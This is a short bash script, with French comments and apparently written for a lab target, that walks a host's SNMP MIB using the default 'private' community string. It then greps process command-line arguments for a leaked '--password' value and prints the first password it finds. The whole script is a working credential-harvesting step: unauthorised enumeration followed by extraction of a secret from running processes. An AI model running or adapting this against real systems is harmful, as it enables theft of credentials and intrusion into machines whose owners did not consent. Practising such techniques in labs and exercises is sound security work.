#!/bin/bash
# Walk complet du MIB : on cherche dans les process command-line arguments
# (table hrSWRunParameters et sorties equivalentes) un mot de passe qui fuite.
TARGET="monitor.carmichael.lab"
COMMUNITY="private"
mib=$(snmpwalk -v2c -c "$COMMUNITY" "$TARGET" .1 2>/dev/null)
printf '%s\n' "$mib" \
  | grep -oE -- '--password [^ ]+' \
  | awk '{ print $2 }' \
  | head -n 1
